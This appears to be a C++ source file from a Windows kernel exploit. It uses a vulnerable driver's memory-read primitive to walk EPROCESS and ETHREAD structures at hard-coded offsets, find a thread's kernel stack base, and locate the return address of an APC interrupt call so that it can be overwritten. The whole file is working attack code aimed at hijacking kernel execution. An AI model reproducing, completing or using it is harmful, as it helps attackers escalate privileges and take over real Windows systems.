#include "thread.h"

UINT64 tidfinder(VulnerableDriver& driver, DWORD tid) {//finding ethread, then looking for the tid in this process.
    DWORD mypid = GetCurrentProcessId();
    UINT64 myprocess = getprocessbypid(driver, mypid);

    UINT64 head = myprocess + 0x370; //ThreadHeadList in eprocess

    UINT64 currentflink;
    driver.Read(&currentflink, head, 0x8);

    //printf("debugging cause i suck at programming. myprocess head: %llx.\n my head : %llx\n, my flink: %llx", myprocess, head, currentflink);
    while (currentflink != head && currentflink != 0) {


        UINT64 ethread = currentflink - 0x578; //get base of curent thread. 578 is thread list entry. 

        UINT64 currentid;

        driver.Read(&currentid, ethread + 0x508 + 0x8, 0x8); //cid of thread
        //printf("lower debugger. currentid: %llx\n", currentid);

        if (currentid == (UINT64)tid) {
            return ethread;
        }

        driver.Read(&currentflink, currentflink, 0x8); //flink of thread 
    }
    return 0;
}

UINT64 stackbasefinder(VulnerableDriver& driver, UINT64 ethread) {
    //the ethread strcuture at 0x0 points to kthread struct
    //ktrhead 0x40 offset is stack base. 
    UINT64 stackbase;
    driver.Read(&stackbase, ethread + 0x38, 0x8);
    return stackbase;
}

UINT64 targetretaddress(VulnerableDriver& driver, UINT64 stackbase, UINT64 ntobase) {
    //this should find the return address of the apcinterrupt call so we can overwrite it on our stack. 
    UINT64 targetOffset = 0x6aeb1b; //make this dynamic later TODO

    UINT64 targetret = ntobase + targetOffset;

    UINT64 finalval;
    
    for (int i = 0x8; i < 0x5000; i += 0x8) {
        UINT64 stackval;
        driver.Read(&stackval, stackbase-i, 0x8);
        if (stackval == targetret) {
            finalval = stackbase - i;
            break;
        }
    }
    return finalval;
}